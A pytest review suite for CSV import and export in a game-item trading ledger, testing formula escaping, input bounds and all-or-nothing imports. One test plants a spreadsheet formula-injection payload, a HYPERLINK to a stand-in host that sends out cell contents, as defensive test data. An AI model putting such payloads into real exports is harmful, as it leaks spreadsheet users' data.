"""G1 review: CSV import and export. Each test states what is expected and fails today,
except the ones named `test_ok_...` (checked and right).

cd wt/backend && uv run pytest tests/test_g1_csv.py -q
"""

from __future__ import annotations

import csv
import io
import time
from typing import Any

import psycopg
import pytest
from fastapi.testclient import TestClient

from tests.test_users import two  # noqa: F401

Two = tuple[TestClient, TestClient, psycopg.Connection]
pytestmark = pytest.mark.db
HEAD = "ts,house_id,sku_id,side,qty,unit_price,total,cut,opp_id,note,source\n"


@pytest.fixture
def pair(two: Two) -> Two:  # noqa: F811
    return two


def _trade(side: str, qty: Any, unit: Any = None, **kw: Any) -> dict[str, Any]:
    return {
        "side": side,
        "qty": qty,
        "unit_price": unit,
        "house_id": 111,
        "sku_id": 1,
        "ts": kw.pop("ts", "2026-12-10T12:00:00Z"),
        **kw,
    }


def _soft(a: TestClient) -> TestClient:
    return TestClient(
        a.app,
        base_url=str(a.base_url),
        headers=dict(a.headers),
        cookies=a.cookies,
        raise_server_exceptions=False,
    )


def _imp(c: TestClient, text: str, dry: bool = False) -> Any:
    return c.post(f"/api/trades/import?dry_run={'true' if dry else 'false'}", content=text.encode())


# ---- export: cells a spreadsheet runs as a formula ------------------------------------


def test_exported_text_cells_do_not_start_a_formula(pair: Two) -> None:
    """bob writes a note; the admin exports bob's ledger (`?user=2`) and opens it in a
    spreadsheet. Expected: no text cell starts with = + - @ (tab, CR)."""
    a, b, _ = pair
    note = '=HYPERLINK("https://example.invalid/?x="&A1,"see")'
    assert b.post("/api/trades", json=_trade("buy", 1, 1, note=note)).status_code == 201
    text = HEAD + "2026-12-10T13:00:00Z,111,1,buy,1,1,,,,+1+1,@SUM(A1)\n"
    assert _imp(b, text).status_code == 200
    rows = list(csv.DictReader(io.StringIO(a.get("/api/trades/export?user=2").text)))
    bad = [
        (k, r[k]) for r in rows for k in ("item_name", "note", "source") if r[k][:1] in "=+-@\t\r" and r[k]
    ]
    assert bad == [], bad  # FAILS: three cells


# ---- import: what the form refuses and the file gets through ---------------------------


def test_import_refuses_a_time_in_the_future_like_the_form(pair: Two) -> None:
    """A typo in the year (2062 for 2026). The form answers "ts must not be in the
    future"; the import stores it. The position then shows 5 units, and their sale today
    is refused ("only 0 are held then")."""
    a, _, _ = pair
    r = _imp(a, HEAD + "2062-12-10T12:00:00Z,111,1,buy,5,100,,,,,\n")
    held = [p["qty"] for p in a.get("/api/positions").json()["items"]]
    sale = a.post("/api/trades", json=_trade("sell", 5, 150, ts=None))
    assert r.status_code == 400, (r.status_code, held, sale.status_code, sale.json())
    # FAILS: (200, [5], 400, {'error': 'sell of 5 units ... but only 0 are held then'})


@pytest.mark.parametrize(
    "row",
    [
        "2026-12-10T12:00:00Z,111,1,buy,1000000000000,1,,,,,",  # qty over INT
        "2026-12-10T12:00:00Z,111,1,buy,1,,1000000000000000000000,,,,",  # total over BIGINT
        "2026-12-10T12:00:00Z,111,1,buy,1,1,,,1000000000000000000000,,",  # opp_id over BIGINT
        "0001-01-01T00:00:00+01:00,111,1,buy,1,1,,,,,",  # time before year 1
        "2026-12-10T12:00:00Z,111,1,buy,1,1,,,,a\x00b,",  # NUL in the note
        '2026-12-10T12:00:00Z,111,1,buy,1,1,,,,"' + "x" * 140_000 + '",',  # a cell over 131,072
    ],
    ids=["qty-10^12", "total-10^21", "opp-10^21", "ts-overflow", "note-NUL", "cell-140k"],
)
def test_import_answers_bad_rows_per_line_not_500(pair: Two, row: str) -> None:
    a, _, _ = pair
    c = _soft(a)
    dry = _imp(c, HEAD + row + "\n", dry=True)
    real = _imp(c, HEAD + row + "\n")
    assert (dry.status_code, real.status_code) == (400, 400), (
        dry.status_code,
        dry.text[:120],
        real.status_code,
        real.text[:120],
    )


def test_import_bounds_match_the_form(pair: Two) -> None:
    """The form allows a quantity up to 10^7 and money up to 10^15; a file is unbounded
    up to the column types. Expected: the same limits."""
    a, _, db = pair
    r = _imp(_soft(a), HEAD + "2026-12-10T12:00:00Z,111,1,buy,2000000000,4000000000,,,,,\n")
    stored = db.execute("SELECT qty, total FROM trade").fetchall()
    assert r.status_code == 400 and stored == [], (r.status_code, stored)
    # FAILS: (200, [(2000000000, 8000000000000000000)])


def test_import_unit_price_and_total_that_disagree(pair: Two) -> None:
    """Export, change the unit price in the spreadsheet (100 -> 60), import: the total
    still says 1,000. Expected: refused per line, or the total follows."""
    a, b, _ = pair
    a.post("/api/trades", json=_trade("buy", 10, 100))
    text = a.get("/api/trades/export").text.replace(",buy,10,100,1000,", ",buy,10,60,1000,")
    assert ",buy,10,60,1000," in text
    r = _imp(b, text)
    t = b.get("/api/trades").json()["items"]
    assert r.status_code == 400 or (t[0]["unit_price"], t[0]["total"]) == (60, 600), t[0]
    # FAILS: stored unit_price 60, total 1000 (the table says 60 each, the cost basis 1,000)


# ---- checked and right ------------------------------------------------------------------


def test_ok_round_trip_with_a_craft_and_a_move(pair: Two) -> None:
    a, b, db = pair
    db.execute("INSERT INTO profession (profession_id, name) VALUES (165, 'Leatherworking')")
    db.execute(
        "INSERT INTO recipe (recipe_id, profession_id, name, crafted_item_id, yield_min,"
        " yield_max, status, source) VALUES (900, 165, 'Thing', 4, 1, 1, 'ok', 'blizzard')"
    )
    db.execute("INSERT INTO recipe_reagent VALUES (900, 2, 3), (900, 3, 1)")
    db.execute("INSERT INTO vendor_item (item_id, price) VALUES (3, 50)")
    a.post("/api/trades", json=_trade("buy", 7, 101, sku_id=2, ts="2026-12-10T09:00:00Z", note=' a,\n"b" '))
    for _i in range(2):
        r = a.post("/api/trades/craft", json={"recipe_id": 900, "crafts": 1, "ts": "2026-12-10T10:00:00Z"})
        assert r.status_code == 201, r.text
    a.post("/api/trades", json=_trade("move", 1, 0, sku_id=4, to_house=117, ts="2026-12-10T11:00:00Z"))
    a.post("/api/trades", json=_trade("sell", 1, 999, sku_id=4, house_id=117, ts="2026-12-10T12:00:00Z"))
    text = a.get("/api/trades/export").text
    assert _imp(b, text).status_code == 200
    assert b.get("/api/trades/export").text == text
    pa = a.get("/api/pnl?from=2026-12-01&to=2026-12-31").json()["total"]
    pb = b.get("/api/pnl?from=2026-12-01&to=2026-12-31").json()["total"]
    assert pa == pb == (999 - 149) - (303 + 50)


def test_ok_import_is_all_or_nothing_and_only_into_the_own_ledger(pair: Two) -> None:
    a, b, db = pair
    text = HEAD + "2026-12-10T12:00:00Z,111,1,buy,5,100,,,,,\n2026-12-10T13:00:00Z,111,1,sell,6,100,,,,,\n"
    r = _imp(b, text)
    assert r.status_code == 400 and r.json()["errors"][0]["line"] == 3
    assert db.execute("SELECT count(*) FROM trade").fetchone() == (0,)
    assert _imp(b, text.replace("sell,6", "sell,5") + "x").status_code == 400  # a broken last row
    assert db.execute("SELECT count(*) FROM trade").fetchone() == (0,)
    assert _imp(b, text.replace("sell,6", "sell,5")).status_code == 200
    assert db.execute("SELECT DISTINCT user_id FROM trade").fetchall() == [(2,)]
    assert a.get("/api/trades").json()["total"] == 0
    # a `user` parameter on the import is ignored: the rows go to the session user
    r = b.post("/api/trades/import?user=1", content=(HEAD + "2026-12-10T12:00:00Z,111,1,buy,1,1,,,,,\n").encode())
    assert r.status_code == 200
    assert db.execute("SELECT DISTINCT user_id FROM trade").fetchall() == [(2,)]


def test_ok_excel_shapes_are_refused_with_a_message(pair: Two) -> None:
    a, _, _ = pair
    semi = HEAD.replace(",", ";") + "2026-12-10T12:00:00Z;111;1;buy;5;100;;;;;\n"
    r = _imp(a, semi)
    assert r.status_code == 400 and "missing columns" in r.json()["errors"][0]["message"]
    r = _imp(a, "\ufeff" + HEAD + "10/12/2026 12:00,111,1,buy,5,100,,,,,\n")
    assert r.status_code == 400 and "ISO 8601" in r.json()["errors"][0]["message"]
    r = _imp(a, HEAD + "2026-12-10T12:00:00+01:00,111,1,buy,5,1.5,,,,,\n")
    assert r.status_code == 400 and "whole number" in r.json()["errors"][0]["message"]
    # a zone is converted, no zone is UTC
    text = HEAD + "2026-12-10T12:00:00+01:00,111,1,buy,5,1,,,,,\n2026-12-10 12:30,111,1,buy,5,1,,,,,\n"
    assert _imp(a, text).status_code == 200
    ts = [t["ts"] for t in a.get("/api/trades").json()["items"]]
    assert ts == ["2026-12-10T12:30:00Z", "2026-12-10T11:00:00Z"]


def test_large_file_timing(pair: Two) -> None:
    """20,000 rows (the limit), 1.1 MB: how long the import holds the API's event loop
    (`import_trades` is `async def` and calls the database directly), and how long each
    ledger page takes afterwards. Printed with -s; the assert is the event-loop one."""
    a, _, _ = pair
    lines = [HEAD]
    for i in range(10_000):
        d = 1 + i % 28
        lines.append(f"2026-{1 + i % 11:02d}-{d:02d}T{i % 24:02d}:00:00Z,111,1,buy,10,100,,,,,\n")
    for i in range(10_000):
        lines.append(f"2026-12-05T{i % 24:02d}:{i % 60:02d}:00Z,111,1,sell,10,150,,,,,\n")
    text = "".join(lines)
    t0 = time.perf_counter()
    r = _imp(a, text)
    t_imp = time.perf_counter() - t0
    assert r.status_code == 200 and r.json()["imported"] == 20_000, r.text[:200]
    out = {"import": round(t_imp, 2), "bytes": len(text)}
    for u in ("/api/trades", "/api/positions", "/api/pnl", "/api/networth", "/api/plan"):
        t0 = time.perf_counter()
        assert a.get(u).status_code == 200
        out[u] = round(time.perf_counter() - t0, 2)
    t0 = time.perf_counter()
    assert a.post("/api/trades", json=_trade("buy", 1, 1, ts=None)).status_code == 201
    out["one more trade"] = round(time.perf_counter() - t0, 2)
    print("\nTIMING", out)
